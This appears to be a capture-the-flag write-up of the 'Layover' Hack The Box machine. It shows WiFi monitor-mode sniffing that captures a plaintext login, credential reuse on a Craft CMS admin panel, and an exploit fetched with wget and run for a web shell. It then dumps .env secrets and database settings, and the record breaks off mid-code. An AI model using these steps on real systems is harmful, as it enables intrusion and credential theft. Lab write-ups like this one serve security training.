---
title: "Layover"
excerpt: "Hack The Box - Medium"
cover: ../uploads/cover_layover.jpg
tags: "Confidential"
---

Box still active

Layover is a medium-difficulty HackTheBox machine built around an airport/airline theme. Rather than relying on a single, isolated vulnerability, the box forces us to chain together several distinct techniques in order to reach full compromise: enumerating a simulated wireless environment, passively intercepting WiFi traffic to recover a plaintext credential, abusing that credential against a Craft CMS instance to gain remote code execution, recovering an encrypted application secret from the CMS's own database and decrypting it with a key pulled from its configuration file, pivoting laterally into an internal network segment using the recovered secret, and finally escalating privileges on that internal host through a real-world CVE affecting the CUPS printing service. Each stage depends directly on the one before it, so we have documented every step in the order it was actually performed, along with the reasoning that led us from one foothold to the next.

## Reconnaissance

We begin, as with any engagement, by mapping out the attack surface of the target. Running an aggressive Nmap scan against the host lets us identify which services are exposed, fingerprint their versions, and get an initial read on the underlying operating system.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/Layover]
└─$ nmap -A -T5 10.129.247.82             
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-20 01:09 -0500
Nmap scan report for 10.129.247.82
Host is up (0.12s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
3389/tcp open  ms-wbt-server Microsoft Terminal Service
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 2 hops
Service Info: OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows

TRACEROUTE (using port 8080/tcp)
HOP RTT       ADDRESS
1   153.42 ms 10.10.14.1
2   153.46 ms 10.129.247.82

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 21.73 seconds
```

The scan results show only two open ports: port 22, running OpenSSH 9.6p1 on Ubuntu, and port 3389, which is reported as `ms-wbt-server` — Microsoft's Terminal Services banner, normally associated with RDP on Windows hosts. This is somewhat misleading, since Nmap's OS fingerprint simultaneously flags the host as a mixture of Linux and MikroTik RouterOS signatures, which hints that the RDP-looking service is not a native Windows Remote Desktop stack but rather some kind of Linux-hosted remote desktop/graphical session broker exposed over the same protocol and port that Windows normally uses. This discrepancy is a useful early signal that the box is not a conventional, single-purpose machine but instead simulates a more complex internal environment.

Because this exercise is explicitly modeled after a real-world contracted penetration test, we are not expected to brute-force or guess our way in. Instead, we are handed a starting set of credentials up front, exactly as a contractor performing an authorized assessment would be given scoped access by the client:

```plaintext
As is common in real life pentests, you will start the Layover box with credentials for the following account contractor / Contractor2026!
```

With a username and password already in hand, the logical next step is to try them against each of the two exposed services, starting with the one that is fastest to test.

### Attempting SSH access first

We try the given credentials against OpenSSH first, since it is the lower-overhead protocol to test and would, if successful, hand us a shell immediately without the need to deal with a full graphical session.

```shell
┌──(kuroshiro㉿playground)-[~/HTB/Layover]
└─$ ssh contractor@10.129.247.82           
The authenticity of host '10.129.247.82 (10.129.247.82)' can't be established.
ED25519 key fingerprint is: SHA256:OZNUeTZ9jastNKKQ1tFXatbeOZzSFg5Dt7nhwhjorR0
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.247.82' (ED25519) to the list of known hosts.
contractor@10.129.247.82's password: 
Permission denied, please try again.
contractor@10.129.247.82's password: 
Permission denied, please try again.
contractor@10.129.247.82's password: 
contractor@10.129.247.82: Permission denied (publickey,password).
```

Every attempt is rejected. This tells us that, whatever the `contractor` account is actually meant to be used for, password authentication over SSH has either been disabled for it or the account itself is restricted to a different access path entirely. Rather than spending more time here, we pivot to the other exposed service.

### Falling back to RDP

Since port 3389 is open and the account didn't work over SSH, we try authenticating against the RDP-like service instead. There are two common tools for this on a Linux attack box — Remmina, which provides a full graphical RDP client, and xfreerdp3, the command-line equivalent that is often preferred for scripting or for environments without a desktop. We note both options for completeness:

```shell
# Using Remmina
┌──(kuroshiro㉿playground)-[~/HTB/Layover]
└─$ remmina -c "rdp://contractor:Contractor2026\!@10.129.247.82"

# Using xfreerdp3
┌──(kuroshiro㉿playground)-[~/HTB/Layover]
└─$ xfreerdp3 /v:10.129.247.82 /u:'contractor' /p:'Contractor2026!' /dynamic-resolution +clipboard
```

Either tool will establish the same underlying session; we opt to use Remmina for this engagement purely because of its graphical interface, which makes it easier to interact with the desktop environment and take screenshots as we go.


![](../screenshots/layover1.png)

The connection succeeds, and we are dropped into a full graphical Linux desktop session running as the `contractor` user — confirming our earlier suspicion that the "Terminal Service" banner on port 3389 belongs to a Linux-based remote desktop stack (most likely xrdp) rather than genuine Windows RDP. This gives us an interactive foothold on the box, which we immediately use to open a terminal and confirm our identity and the nature of the underlying system.

```shell
contractor@airside-ws01:~$ id
uid=1001(contractor) gid=1001(contractor) groups=1001(contractor),27(sudo),111(netdev),121(wireshark)
contractor@airside-ws01:~$ uname -a
Linux airside-ws01 6.8.0-142-generic #142-Ubuntu SMP PREEMPT_DYNAMIC Wed Sep  2 14:24:27 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux
```

The output is immediately telling. We are logged in as `contractor` on a host named `airside-ws01` — a name that strongly implies this machine represents a workstation situated "airside" at an airport, i.e., on the secure side of the terminal used by staff and ground crew. The group membership is just as significant as the hostname: besides the default `sudo` group, the account also belongs to `netdev` (networking device management) and, notably, `wireshark`. Membership in the `wireshark` group on Linux specifically grants a non-root user the ability to capture raw packets from network interfaces without needing full root privileges (via capabilities applied to `dumpcap`). Seeing this group assigned to our low-privileged account is a strong indicator that packet capture and network interface manipulation are intended to be part of the attack path, so we make a mental note to focus our enumeration on networking first.

### Discovering the wireless interfaces

Acting on that hint, we start enumerating the host's network configuration to see exactly what kind of interfaces we have available to us.

```shell
contractor@airside-ws01:~$ ifconfig
eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.159.143.45  netmask 255.255.255.0  broadcast 10.159.143.255
        inet6 fe80::216:3eff:fe83:ea41  prefixlen 64  scopeid 0x20<link>
        inet6 fd42:3ff5:6554:20e5:216:3eff:fe83:ea41  prefixlen 64  scopeid 0x0<global>
        ether 00:16:3e:83:ea:41  txqueuelen 1000  (Ethernet)
        RX packets 53  bytes 6356 (6.3 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 97  bytes 10554 (10.5 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0
        inet6 ::1  prefixlen 128  scopeid 0x10<host>
        loop  txqueuelen 1000  (Local Loopback)
        RX packets 9846  bytes 12683675 (12.6 MB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 9846  bytes 12683675 (12.6 MB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

wlan2: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        ether 02:00:00:00:02:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0

wlan3: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        ether 02:00:00:00:03:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Beyond the expected loopback and wired `eth0` interfaces, the workstation also exposes two wireless interfaces, `wlan2` and `wlan3`, both currently unconfigured and without an assigned IP address. The presence of actual 802.11 wireless interfaces on a machine reachable primarily over SSH/RDP is highly unusual for a HackTheBox box, since lab environments are almost always confined to wired, routable networks. This oddity is exactly the kind of signal that tells us wireless interaction is deliberately part of the intended path to the initial foothold, so we immediately prioritize investigating these interfaces further.

Before diving into the wireless side, we also take a moment to check what's reachable over the browser on this desktop session, since a "workstation" at an airport gate plausibly has a captive portal or internal web application bound to it.

![](../screenshots/layover2.png)

The browser shows a captive-portal-style page for "HTB International · Passenger WiFi," confirming that we are connected to (or at least able to browse) a wireless network tied to this fictional airport's public WiFi infrastructure. This is strong confirmation that our earlier observation about the wireless interfaces was correct — there genuinely is a wireless network in play here, and it is presented to us as the kind of open guest WiFi that ordinary passengers would use at an airport terminal. We also note a staff notice embedded in the page pointing at an internal "Miles" portal, which we will return to later once we have credentials to use against it.

### Identifying the wireless driver and simulated radios

Before attempting to interact with the wireless interfaces, we want to understand what is actually backing them — whether this is real hardware, a USB WiFi dongle passed through to the VM, or something else entirely. We start by listing the physical radios and their associated interfaces with `iw`:

```shell
contractor@airside-ws01:~$ iw dev
phy#3
	Interface wlan3
		ifindex 7
		wdev 0x300000001
		addr 02:00:00:00:03:00
		type managed
		txpower 20.00 dBm
		multicast TXQ:
			qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcoltx-bytes	tx-packets
			0	0	0	0	0	0	0	00
phy#2
	Unnamed/non-netdev interface
		wdev 0x200000002
		addr 42:00:00:00:02:00
		type P2P-device
		txpower 20.00 dBm
	Interface wlan2
		ifindex 6
		wdev 0x200000001
		addr 02:00:00:00:02:00
		type managed
		txpower 20.00 dBm
		multicast TXQ:
			qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcoltx-bytes	tx-packets
			0	0	0	0	0	0	0	00
```

Each interface is associated with its own physical wireless device (`phy#2` and `phy#3`). The `ifindex` represents the interface's system index, while `addr` identifies its MAC address. Both interfaces have a configured transmission power of 20 dBm.

An interesting detail is that `wlan3` and `wlan2` are assigned different physical radio identifiers, indicating that they can be configured independently. This is useful for our enumeration because we can use one interface to connect to the wireless network while configuring the other for packet monitoring.

Additionally, `wlan2` has an associated `P2P-device` interface, which indicates support for WiFi Direct functionality. In practice this detail isn't something we end up leveraging directly, but it reinforces that these interfaces are backed by a fairly full-featured 802.11 stack rather than a stripped-down emulation that only supports a single mode.

We can also inspect the loaded kernel module responsible for providing these radios, which will confirm once and for all whether we're dealing with real or virtual hardware:

```shell
contractor@airside-ws01:~$ lsmod | grep mac80211_hwsim
mac80211_hwsim        126976  0
mac80211             1744896  1 mac80211_hwsim
cfg80211             1368064  2 mac80211_hwsim,mac80211
```

The output confirms that the `mac80211_hwsim` module is currently loaded, indicating that the machine uses a simulated wireless hardware environment rather than relying entirely on physical WiFi adapters. Additionally, the `mac80211` module provides the underlying wireless networking framework, while `cfg80211` handles wireless configuration and communication between the kernel and wireless drivers. This confirms that the two wireless interfaces are backed by Linux's wireless simulation framework, allowing us to interact with virtual WiFi networks and perform wireless traffic analysis within the machine. In other words, the box's author has used `mac80211_hwsim` to emulate an entire airport WiFi environment purely in software, which lets the challenge model realistic WiFi attack surface (association, beaconing, traffic capture) without needing physical radios — and it also means every "radio" we interact with is really just a kernel-level simulation running on the same host, so nothing we do here requires physical proximity or real RF hardware.

### Scanning for nearby networks

With a clearer picture of the wireless subsystem, we use `wlan2` to perform an active scan for any SSIDs broadcasting nearby (in this simulated environment, "nearby" simply means "known to the hwsim framework on this host"):

```shell
contractor@airside-ws01:~$ sudo iw dev wlan2 scan 2>/dev/null | grep SSID
	SSID: HTB International WiFi
		 * Multiple BSSID
		 * SSID List
```

This tells us that a wireless network named `HTB International WiFi` is available, matching the name shown earlier in the browser's captive portal page. This confirms the two observations tie together: the wireless network we can see from `iw` is the exact same network whose captive portal we already glimpsed through the browser.

The challenge's original configuration uses an open wireless network, meaning it does not require a WiFi password. This matters because it means there is no WPA/WPA2 handshake to capture or crack in order to join the network — we can simply associate directly, which considerably lowers the bar for the next step.

### Associating to the wireless network

We connect to the discovered SSID using NetworkManager's command-line interface, which handles the entire association process (open-authentication handshake, DHCP lease, etc.) for us in a single command:

```shell
contractor@airside-ws01:~$ nmcli dev wifi connect "HTB International WiFi" ifname wlan2
Device 'wlan2' successfully activated with '948c9ad1-a441-4e82-ae98-5cacc3f2d99b'.
```

As you can see, it's successful now let's verify:

```shell
contractor@airside-ws01:~$ ip a show wlan2
6: wlan2: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether 02:00:00:00:02:00 brd ff:ff:ff:ff:ff:ff
    inet 10.13.37.182/24 brd 10.13.37.255 scope global dynamic noprefixroute wlan2
       valid_lft 43165sec preferred_lft 43165sec
    inet6 fe80::6122:b67c:c68c:f907/64 scope link noprefixroute 
       valid_lft forever preferred_lft forever
```

We now have an IP! This means we're successfully connected, the next thing that we will do is to inspect its traffic.

For this, we will use the second wireless interface, `wlan3`.

### Step 2.1 – Configuring wlan3 for monitor mode

Now that `wlan2` is busy maintaining our actual association to the network (and therefore only sees traffic addressed to or from our own MAC address), we need a second interface dedicated purely to eavesdropping on all wireless traffic in range, regardless of destination. This is precisely what monitor mode is for.

Unlike managed mode, which is normally used when connecting to a WiFi access point, monitor mode allows a wireless interface to capture wireless frames without associating with the access point. Monitor mode effectively turns the radio into a passive sniffer: instead of filtering frames down to only those relevant to an active association, it hands every 802.11 frame it hears on the tuned channel up to userspace, which is exactly the behavior we need in order to intercept other clients' traffic on the same network.

First, bring the interface down. We need to take the interface out of its current operating state before we are permitted to change its mode:

```shell
contractor@airside-ws01:~$ sudo ip link set wlan3 down
```

Let's Change its interface type to monitor mode. This instructs the `cfg80211`/`mac80211` stack to reconfigure the virtual radio so that it stops acting like a normal WiFi client and instead behaves like a dedicated capture device:

```shell
contractor@airside-ws01:~$ sudo iw dev wlan3 set type monitor
```

Now let's bring the Bring the interface back up once again, which re-enables it under its new monitor-mode configuration:

```shell
contractor@airside-ws01:~$ sudo ip link set wlan3 up
```

Now let's verify the configuration worked by querying the interface's current state directly:

```shell
contractor@airside-ws01:~$ iw dev wlan3 info
Interface wlan3
	ifindex 7
	wdev 0x300000001
	addr 02:00:00:00:03:00
	type monitor
	wiphy 3
	channel 1 (2412 MHz), width: 20 MHz (no HT), center1: 2412 MHz
	txpower 20.00 dBm
	multicast TXQ:
		qsz-byt	qsz-pkt	flows	drops	marks	overlmt	hashcol	tx-bytes	tx-packets
		0	0	0	0	0	0	0	0		0
```

It's now in monitor mode!! The `type monitor` line confirms the interface has successfully transitioned, though at this point it is still parked on channel 1 (2412 MHz) by default — the channel it happens to have been initialized on — rather than the channel actually used by the target network, so a bit more configuration is still required before we can capture anything meaningful.

### Step 2.2 – Identifying the target access point's channel

To capture traffic between legitimate wireless clients and the access point, our monitoring interface needs to be tuned to the exact same radio channel that the access point itself is operating on — 802.11 monitor mode only receives frames on whichever single channel the radio is currently set to, so being even one channel off would mean capturing nothing. We go back to our already-associated `wlan2` interface and run another scan, this time paying attention to the full detail of the beacon/probe-response information rather than just the SSID:

```shell
contractor@airside-ws01:~$ sudo iw dev wlan2 scan
BSS 02:00:00:00:00:00(on wlan2) -- associated
	last seen: 2859.237s [boottime]
	TSF: 1797749374036211 usec (20807d, 06:49:34)
	freq: 2437.0
	beacon interval: 100 TUs
	capability: ESS ShortSlotTime (0x0401)
	signal: -30.00 dBm
	last seen: 0 ms ago
	Information elements from Probe Response frame:
	SSID: HTB International WiFi
	Supported rates: 1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 
	DS Parameter set: channel 6
	ERP: Barker_Preamble_Mode
	Extended supported rates: 24.0 36.0 48.0 54.0 
	Supported operating classes:
		 * current operating class: 81
	Extended capabilities:
		 * Extended Channel Switching
		 * Multiple BSSID
		 * SSID List
		 * Operating Mode Notification
```

The wireless access point was discovered operating on channel 6. The `DS Parameter set: channel 6` field spells this out directly, and the reported frequency of 2437.0 MHz is simply the standard center frequency that corresponds to channel 6 in the 2.4 GHz band, which we can cross-reference against the usual 802.11 channel-to-frequency mapping:

For reference, here's the table based on the frequency

| WiFi Channel | Frequency (MHz) |
|:------------:|:---------------:|
| 1 | 2412 |
| 2 | 2417 |
| 3 | 2422 |
| 4 | 2427 |
| 5 | 2432 |
| 6 | 2437 |
| 7 | 2442 |
| 8 | 2447 |
| 9 | 2452 |
| 10 | 2457 |
| 11 | 2462 |
| 12 | 2467 |
| 13 | 2472 |
| 14 | 2484 |

Let's onfigure `wlan3` to listen on the same channel. Having confirmed the correct channel number from the table above, we lock our monitor-mode interface onto it:

```shell
contractor@airside-ws01:~$ sudo iw dev wlan3 set channel 6
```

This is important because your monitoring interface needs to be tuned to the channel used by the target access point to capture its wireless traffic. If we skipped this step, `wlan3` would remain parked on channel 1 and would never see a single frame belonging to the `HTB International WiFi` network, since the two channels use entirely different carrier frequencies.

### Step 2.3 – Capturing HTTP POST requests over the air

With `wlan3` now correctly tuned to channel 6 and sitting in monitor mode, we are in a position to passively capture every 802.11 frame exchanged on that channel — including, if we are fortunate enough to catch it at the right moment, any plaintext HTTP traffic sent by other clients associated with the same open network.

We will use `tshark`, the command-line version of Wireshark, to inspect network traffic. Rather than dumping the entire capture to disk and sifting through it afterwards, we build a display filter and a field extraction expression that immediately isolates HTTP POST requests and pulls out the URL-encoded form fields they carry — this lets us watch for submitted login forms in near real time:

```shell
contractor@airside-ws01:~$ tshark -i wlan3 -Y 'http.request.method=="POST"' -T fields -e ip.src -e http.request.full_uri -e urlencoded-form.key -e urlencoded-form.value
Capturing on 'wlan3'
10.13.37.132	http://portal.international.htb/miles/login.php	username,password	jenny,Fl1ghtDeck2026!
```

The capture almost immediately pays off: a client at `10.13.37.132` submits a POST request to `http://portal.international.htb/miles/login.php` — exactly the internal "Miles" employee portal that the captive-portal notice had pointed us toward earlier — and because the request travels in plaintext over HTTP (no TLS), `tshark` is able to decode the URL-encoded form body directly, handing us the submitted `username` and `password` fields in the clear.

There we are, we've got a credentials

```plaintext
jenny:Fl1ghtDeck2026!
```

This single intercepted login is the pivot point of the entire wireless phase: it converts us from "a contractor with workstation access and no real foothold into the application layer" into "an attacker in possession of a legitimate employee's portal credentials," which is exactly what we need to move into the Miles web application itself.

## Exploiting the Miles Portal and Craft CMS

Let's go back to the web app portal earlier, notice these note:

![](../screenshots/layover3.png)

This staff notice reiterates the exact URL we already saw show up in our packet capture — `http://portal.international.htb/miles/` — confirming that the login request we intercepted really was aimed at this internal employee-facing portal, and giving us a convenient, clickable entry point into it directly from the captive portal page.

Same URL we've got during our capture now let's login using jenny's credentials:

![](../screenshots/layover4.png)

We submit `jenny` as the membership ID/email alongside the recovered password, `Fl1ghtDeck2026!`, on the Miles member sign-in form.

Now let's login:

![](../screenshots/layover5.png)

We're in!! But there's nothing useful here.. The authenticated session simply shows us Jenny Crawford's frequent-flyer dashboard — her mileage balance, lounge access tier, an upcoming booking confirmation code, and recent flight activity. None of this is directly exploitable; it's the kind of ordinary, low-privilege customer-facing data we would expect a loyalty-program member to see, with nothing resembling an injection point, file upload, or administrative function exposed anywhere on the page.

Since the member-facing side of the application is a dead end, we turn our attention to whatever administrative interface might exist behind the scenes for the same underlying CMS/application platform.

Now let's look at the admin interface:

![](../screenshots/layover6.png)

Navigating to `/admin/login` reveals a completely separate authentication form, and the small "craft cms" logo at the bottom of the page is the first explicit confirmation of what content-management platform is actually powering this site: Craft CMS, a PHP-based CMS built on the Yii2 framework. Given that `jenny` is an authenticated member of staff at this fictional airline and CMS admin panels are frequently reused by the same personnel who manage customer-facing accounts, it's worth testing whether her credentials carry over to this separate login as well.

Now let's use `jenny`'s credentials:

![](../screenshots/layover7.png)

We're in!! The credential reuse pays off immediately, and we land on the Craft CMS administrative dashboard. Critically, the footer of the dashboard explicitly discloses the exact product and version running on the backend:

As you can see that it's using Craft CMS and the version is 5.9.8, let's see if we can find some CVE for that specific version.

Having an exact version number in hand turns this from a vague "it's Craft CMS" observation into something we can directly research against public vulnerability databases and exploit repositories.

And it's vulnerable to CVE-2026-31857, now here's a [PoC](https://github.com/0Asylum/CVE-2026-31857) for it. This CVE affects the specific 5.9.8 release of Craft CMS and — in line with the way these administrative-takeover style Craft CMS bugs typically work — allows an authenticated administrative user to leverage the CMS's own template engine or plugin/asset handling internals to achieve remote code execution on the underlying web server, effectively turning admin-panel access into shell-level access.

After cloning, let's transfer it to our target. We stand up a simple local HTTP server on our attacking machine to serve the PoC script, then retrieve it from the target over the wireless network connection we already established:

```shell
# Attacker
┌──(kuroshiro㉿playground)-[~/HTB/Layover/CVE-2026-31857]
└─$ python3 -m http.server 6666
Serving HTTP on 0.0.0.0 port 6666 (http://0.0.0.0:6666/) ...

# Target
contractor@airside-ws01:/tmp$ wget 10.10.15.151:6666/poc.py
--2026-12-20 07:09:15--  http://10.10.15.151:6666/poc.py
Connecting to 10.10.15.151:6666... connected.
HTTP request sent, awaiting response... 200 OK
Length: 5761 (5.6K) [text/x-python]
Saving to: ‘poc.py’

poc.py                                         100%[=================================================================================================>]   5.63K  --.-KB/s    in 0.006s  

2026-12-20 07:09:15 (999 KB/s) - ‘poc.py’ saved [5761/5761]
```

With the script now sitting on the target workstation's filesystem, we execute it directly against the live Craft CMS install, supplying the application's base URL and Jenny's username so the PoC can authenticate and then weaponize the vulnerability on our behalf.

Now let's execute it to our target:

```shell
contractor@airside-ws01:/tmp$ python3 poc.py http://portal.international.htb/ jenny
Password: 
[+] Session established!
cmd> id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

It works!! The exploit authenticates as `jenny`, establishes a session against the CMS, and drops us into an interactive pseudo-shell running as `www-data` — the low-privileged service account under which the web server (and, by extension, the Craft CMS/PHP application) executes. This is our first piece of genuine code execution on the actual application server behind `portal.international.htb`, as distinct from the `airside-ws01` workstation we had been operating from up to this point. From here on, every command prefixed with `cmd>` represents something executed through this web-shell-like interface rather than a native terminal, which is why we no longer see a conventional shell prompt.

### Enumerating the Craft CMS install as www-data

It works!! Now let's enumerate more.

#### Shift toward Aporter: Key + Known Cryptographic Processes

With code execution established, our priority shifts to hunting for stored secrets, configuration files, or database contents that might let us escalate further — specifically, anything that could lead us toward a real system account (rather than the web-service account we currently hold). We start with a basic directory listing of the web root to get our bearings.

```shell
cmd> ls -al
total 132
drwxr-xr-x  5   197108   197121  4096 Aug 12 17:12 .
drwxr-xr-x  8   197108   197121  4096 Sep  9 16:17 ..
-rw-r--r--  1 www-data www-data   283 May 13  2026 .htaccess
drwxr-xr-x  2 www-data www-data  4096 Aug 12 17:12 assets
drwxr-xr-x 25 www-data www-data  4096 Aug 10 19:05 cpresources
-rw-r--r--  1 www-data www-data 13477 Aug 12 17:12 dining.html
-rw-r--r--  1 www-data www-data 10213 Aug 12 17:12 flights.html
-rw-r--r--  1 www-data www-data 14221 Aug 20 14:41 index.html
-rw-r--r--  1 www-data www-data   258 May 13  2026 index.php
drwxr-xr-x  2 www-data www-data  4096 Aug 12 17:13 miles
-rw-r--r--  1 www-data www-data 58163 Aug 12 17:12 terminal.html
cmd> cd ..

cmd> ls -al
total 372
drwxr-xr-x  8   197108   197121   4096 Sep  9 16:17 .
drwxr-xr-x  4   197108   197121   4096 Sep 23 13:14 ..
-rw-r--r--  1 www-data www-data    753 Aug 10 18:37 .env
-rw-r--r--  1 www-data www-data    411 May 13  2026 .env.example.dev
-rw-r--r--  1 www-data www-data    623 May 13  2026 .env.example.production
-rw-r--r--  1 www-data www-data    619 May 13  2026 .env.example.staging
-rw-r--r--  1 www-data www-data     31 May 13  2026 .gitignore
-rw-r--r--  1 www-data www-data    553 May 13  2026 bootstrap.php
-rw-r--r--  1 www-data www-data    630 Aug 11 13:29 composer.json
-rw-r--r--  1 www-data www-data 314414 Jul 15 21:17 composer.lock
drwxr-xr-x  4   197108   197121   4096 Aug 11 13:29 config
-rwxr-xr-x  1 www-data www-data    309 May 13  2026 craft
drwxr-xr-x  3   197108   197121   4096 Aug 11 13:29 modules
drwxr-xr-x  5 www-data www-data   4096 Jul 15 21:21 storage
drwxr-xr-x  2 www-data www-data   4096 May 13  2026 templates
drwxr-xr-x 54 www-data www-data   4096 Jul 15 21:18 vendor
drwxr-xr-x  5   197108   197121   4096 Aug 12 17:12 web
```

The first listing shows the public web root (`dining.html`, `flights.html`, `terminal.html`, and the `miles/` application we already explored through the browser). Stepping up one directory, however, reveals the actual Craft CMS project root — complete with `composer.json`/`composer.lock` (confirming the PHP dependency manager used), a `config/` directory, the `craft` CLI entry-point script, and — most importantly for us — a `.env` file. Environment files are the conventional place where PHP frameworks like Craft/Yii2 store sensitive runtime configuration (database credentials, API keys, and application secrets) outside of version control, so this is immediately our next target.

Let's see the contents of .env maybe we can get something useful here:

```shell
cmd> cat .env
# Read about configuration, here:
# https://craftcms.com/docs/5.x/configure.html

# The application ID used to to uniquely store session and cache data, mutex locks, and more
CRAFT_APP_ID=CraftCMS--41606de1-cf7a-4fc5-8b1e-6f746d801adf

# The environment Craft is currently running in (dev, staging, production, etc.)
CRAFT_ENVIRONMENT=production

# General settings
CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr
CRAFT_DEV_MODE=false
CRAFT_ALLOW_ADMIN_CHANGES=false
CRAFT_DISALLOW_ROBOTS=true

CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=CraftDB_pw_2026
CRAFT_DB_TABLE_PREFIX=

PRIMARY_SITE_URL=http://portal.international.htb/
CRAFT_ENABLE_TWIG_SANDBOX=true
```

A username and password and a Security Key of Craft. This single file hands us two extremely valuable pieces of information at once: working MySQL credentials for the `craft` database (`craftuser` / `CraftDB_pw_2026`), and the application's `CRAFT_SECURITY_KEY`. The security key is especially significant because Craft CMS (via the underlying Yii2 framework) uses this value as the root secret for all of its symmetric encryption operations — meaning that any data the application has encrypted for its own internal use can, in principle, be decrypted again by anyone who holds this same key.

Let's see what's in the database. We'll try to connect in interactive mode, but the PoC shell doesn't allow it, so we'll use commands to read everything in real time. We first enumerate the available tables so we know where to focus our attention:

```shell
cmd> mysql -h 127.0.0.1 -u craftuser -p'CraftDB_pw_2026' craft -e 'SHOW TABLES;'
Tables_in_craft
addresses
announcements
assetindexdata
assetindexingsessions
assets
assets_sites
authenticator
bulkopevents
categories
categorygroups
categorygroups_sites
changedattributes
changedfields
contentblocks
craftidtokens
deprecationerrors
drafts
elementactivity
elements
elements_bulkops
elements_owners
elements_sites
entries
entries_authors
entrytypes
fieldlayouts
fields
globalsets
gqlschemas
gqltokens
htbairways_settings
imagetransformindex
imagetransforms
info
migrations
miles_members
plugins
projectconfig
queue
recoverycodes
relations
resourcepaths
revisions
searchindex
searchindexqueue
searchindexqueue_fields
sections
sections_entrytypes
sections_sites
sequences
sessions
shunnedmessages
sitegroups
sites
sso_identities
structureelements
structures
systemmessages
taggroups
tags
tokens
usergroups
usergroups_users
userpermissions
userpermissions_usergroups
userpermissions_users
userpreferences
users
volumefolders
volumes
webauthn
widgets
```

Most of these tables are standard, built-in Craft CMS schema objects (entries, assets, users, sessions, and so on). One table, however, immediately stands out as custom and purpose-built for this specific application rather than part of Craft's stock schema: `htbairways_settings`. A table name like this, sitting alongside otherwise generic CMS tables, strongly suggests it was added by a custom plugin or module specifically to hold application-level configuration — exactly the kind of place where a developer might have stashed a sensitive credential.

The table `htbairways_settings` It's the one that seems most interesting at first glance. Let's see what's inside it:

```shell
cmd> mysql -h 127.0.0.1 -u craftuser -p'CraftDB_pw_2026' craft -e 'SELECT * FROM htbairways_settings;'
id	name	value	dateCreated	dateUpdated
1	mailRelayPassword	u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=	2026-07-16 03:19:52	2026-07-16 03:19:52
2	mailRelayHost	mail.htbairways.htb	2026-08-11 13:31:23	2026-08-11 13:31:23
3	mailRelayPort	587	2026-08-11 13:31:23	2026-08-11 13:31:23
4	mailRelayUser	aporter	2026-08-11 13:31:23	2026-08-11 13:31:23
```

This is a gold mine: the table stores the configuration for an outbound SMTP mail relay, including a host (`mail.htbairways.htb`), a port (587, the standard submission port), and — crucially — a username, `aporter`. The password field, however, isn't stored as plaintext or even as a conventional one-way hash; it's a long, structured, Base64-like blob.

It's not even a hash—it's a blob—but we have the `KEY` to decode it. You have to figure out how it was encrypted. Given that we already extracted `CRAFT_SECURITY_KEY` from the `.env` file a moment ago, and knowing that Craft/Yii2 applications routinely use their security key to encrypt sensitive settings exactly like this, the logical next step is to work out precisely which encryption scheme Yii2 uses internally and then reproduce it ourselves offline.

### Reverse-engineering the encryption scheme

Now let's explore the logic of the source code for more infos about it.

After enumerating I've found this particular php file in /console/controllers that implements the logic responsible for retrieving and using this exact setting:

```shell
cmd> cat MilesController.php

    private function relayConfig(): array
    {
        $kv = array_column(
            (new Query())->select(['name', 'value'])->from('{{%htbairways_settings}}')->all(),
            'value',
            'name'
        );

        $securityKey = Craft::$app->getConfig()->getGeneral()->securityKey;
        $password = Craft::$app->getSecurity()
            ->decryptByKey(base64_decode($kv['mailRelayPassword']), $securityKey);

        return [
